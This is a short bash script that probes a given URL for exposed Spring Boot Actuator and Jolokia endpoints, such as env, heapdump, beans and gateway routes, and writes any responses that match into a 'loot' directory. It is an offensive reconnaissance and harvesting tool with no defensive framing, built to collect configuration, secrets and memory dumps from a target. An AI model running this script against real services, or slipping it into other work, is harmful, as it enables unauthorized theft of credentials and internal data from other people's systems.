#!/usr/bin/env bash
set -u; U=${1:?url}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
for E in /actuator/env /actuator/health /actuator/heapdump /actuator/mappings /actuator/beans /actuator/gateway/routes /env /jolokia/version; do
  B=$(curl -sk -m 15 "${U%/}$E" 2>/dev/null)
  if grep -qiE '"activeProfiles"|"propertySources"|"status":"UP"|"contexts"|"beans"|"routes"' <<<"$B"; then
    echo "ACTUATOR $E"; echo "$B" > "$L/actuator-$(date +%H%M%S).txt"
  else echo "-    $E"; fi
done
